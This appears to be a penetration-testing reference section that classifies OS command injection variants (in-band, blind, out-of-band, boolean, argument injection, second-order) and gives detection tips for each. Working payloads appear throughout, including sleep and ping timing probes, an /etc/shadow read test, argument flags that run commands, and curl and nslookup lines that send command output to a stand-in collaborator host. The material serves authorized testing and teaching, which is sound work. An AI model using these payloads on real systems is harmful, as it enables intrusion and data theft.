# Types & Variants

How command injection manifests, how to detect each, and how they differ. The split
that matters most is **what channel you get back** (in-band → blind → OOB) and
**which bug it is** (command/metacharacter vs argument/option). Foundation:
[PortSwigger — OS command injection](https://portswigger.net/web-security/os-command-injection).

Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

---

## By result channel

### In-band / results-returned ★
The command's stdout/stderr is reflected somewhere in the HTTP response. The easy
case and the easiest to prove.

- **Detect:** append a command whose output is unmistakable and read the response.
  ```
  ‹orig›; id
  ‹orig› | whoami
  ‹orig› && uname -a
  ```
- **Confirm it's really exec** (not reflection): use a command that *computes*
  something a filter can't fake, e.g. `expr 131071 \* 65537` → `8589803519`, or
  `echo $((7*7))` → `49`. Output of a calculation you didn't send = execution.
- ⚑ Output may be truncated, HTML-escaped, or only the *first line* shown. Pipe
  through `tr '\n' ' '`, or redirect to a file and read it, when formatting hides it.

### Blind (no output returned)
The command runs but its output never reaches you. The common real-world case.
You need an *oracle* — something observable that differs when the command runs.
Three oracles, in order of reliability:

- **Time-based** (`06` §time): inject a delay and measure response time.
  ```
  ‹orig›; sleep 10
  ‹orig› & ping -c 10 127.0.0.1 &        # ~10s (loopback, predictable)
  ‹orig› || ping -n 10 127.0.0.1         # Windows (-n count)
  ```
  Compare against a 0-second baseline (`sleep 0`) to rule out noise. ★ The universal
  first move when nothing comes back.
- **Out-of-band / OAST** (`06` §oob): force a DNS/HTTP lookup to a host you control.
  ```
  ‹orig›; nslookup ‹ID›.oast.site
  ‹orig›; curl http://‹ID›.oast.site/
  ```
  A hit in your collaborator/interactsh log = execution, *and* a channel to exfil
  (embed output in the subdomain). Works even when outbound TCP is firewalled but
  DNS resolves.
- **Output redirection / file-write oracle** (`06` §redirect): write output to a
  web-readable path and fetch it.
  ```
  ‹orig› & whoami > /var/www/static/o.txt &      → GET /o.txt
  ```

### Time-based blind
A sub-type of blind where **timing is the only signal**. Also the backbone of blind
data exfiltration: make the delay *conditional* on a byte of the answer.
```
‹orig›; if [ $(whoami|cut -c1) = r ]; then sleep 10; fi
```
See `06` §time for the char-walk.

### Out-of-band (OOB / OAST)
Also blind, but the signal arrives on a **separate network channel** (DNS/HTTP) to
your collaborator rather than via timing. Preferred when available: faster, carries
data, and survives response-channel suppression. Exfil by embedding command output
in the DNS label:
```
‹orig›; nslookup `whoami`.‹ID›.oast.site               # Unix backtick
‹orig›; curl http://‹ID›.oast.site/?x=$(id|base64)     # HTTP, base64 to survive DNS charset
```
Full exfil patterns in `06` §oob.

### Error-based / boolean
No stdout and no OAST egress, but the response **differs** (status code, length, an
error string) depending on whether a command succeeded. Turn any true/false fact
into a visible difference:
```
‹orig›; test -r /etc/shadow && echo YES || echo NO     # if output shows
‹orig›; [ $(id -u) -eq 0 ] && sleep 5                   # combine with time oracle
```
Useful when even DNS is blocked; slow but reliable. (`06` §boolean)

---

## By bug class

### Command injection (metacharacter / shell) ★
Input is concatenated into a **string passed to a shell** (`system()`, `popen()`,
`exec("/bin/sh","-c",cmd)`, backticks, `ProcessBuilder("sh","-c",…)`, Node
`child_process.exec`). The shell re-parses the whole string, so shell metacharacters
in your input become syntax.
- **Signature sinks:** PHP `system/exec/shell_exec/passthru/proc_open/\`\``, Python
  `os.system/os.popen/subprocess.*(shell=True)/commands.*`, Node
  `child_process.exec/execSync`, Ruby `system/\`\`/%x/open("|…")/Kernel.exec`, Java
  `Runtime.exec` **when wrapped in `sh -c`**, Perl `open`/backticks/`system` with a
  single string, Go `exec.Command("sh","-c",…)`.
- **Break out with:** `;` `|` `||` `&` `&&` newline `` `…` `` `$(…)` (full matrix in
  `04`).

### Argument / option injection
Input is passed as a **separate argv element** to a specific program — no shell, so
`;`/`|`/`` ` `` are inert data. But the program's own option parser will treat a value
beginning with `-`/`--` as a **flag**. Many flags are dangerous:
- `tar … --checkpoint-action=exec=sh` → runs a command
- `curl -o ‹file›` / `--config ‹file›` → write/arbitrary-config
- `ssh -oProxyCommand=…` → runs a command
- `git clone --upload-pack=…` / `ext::sh -c …` → runs a command
- `find … -exec … ;` → runs a command
- **Signature sinks:** `execve`/`execvp`, PHP `escapeshellarg`-ed single args
  (escaping stops metachars but **not** leading-dash options!), Python
  `subprocess.run([bin, userinput])`, Go `exec.Command(bin, userinput)` — any
  "safe" array-form exec where *you still control one argument*.
- **Detect:** does a leading `-`/`--` change behaviour? Send `--help`, `--version`,
  or a known benign flag and watch for different output/errors. Full catalog `07`.
- ⚑ `escapeshellarg()`/array-exec defeats *command* injection but is still vulnerable
  to *argument* injection. This is why "we use parameterized exec" is not a complete
  fix. See [Snyk — argument injection in git & mercurial](https://snyk.io/blog/argument-injection-when-using-git-and-mercurial/)
  and [Sonar — argument injection in VS Code / developer tools](https://www.sonarsource.com/blog/securing-developer-tools-argument-injection-in-vscode/).

### Second-order / stored
The injected value is **stored** and executed later by a *different* process — a cron
job, a queue worker, a backup/report generator, a log processor, an admin tool that
shells out over stored data. The request you inject with shows nothing; the command
fires minutes/hours later elsewhere.
- **Hunt:** plant a unique OAST payload (`; nslookup ‹loc›.‹ID›.oast.site`) in every
  stored field — hostname, filename, device name, display name, cron/command config,
  SNMP community, webhook URL — then wait and watch your collaborator. A delayed hit
  tells you *which stored field* and *which background job* is vulnerable.
- Common triggers: `cron`/`at`, log rotation/parsing, antivirus/thumbnailer on
  upload, backup scripts tarring user-named files, monitoring that pings stored hosts.

---

## Quick differentiator table

| Signal you see | Likely variant | First payload |
|---|---|---|
| Command output in response | in-band | `; id` |
| Response identical but slow when expected | time-based blind | `; sleep 10` vs `; sleep 0` |
| Nothing in response, but DNS/HTTP hit lands | OOB | `; nslookup ‹ID›.oast.site` |
| Response length/error toggles with a condition | error/boolean | `; [ … ] && sleep 5` |
| Metachars inert, but `-`/`--` changes behaviour | argument injection | `--version` / `-o x` |
| Fires later / elsewhere | second-order | stored OAST canary |

> Reminder: confirm execution with the least-invasive oracle first (`sleep`/OAST),
> keep callbacks on your own infra, and read only benign files until you've scoped
> impact with the client.
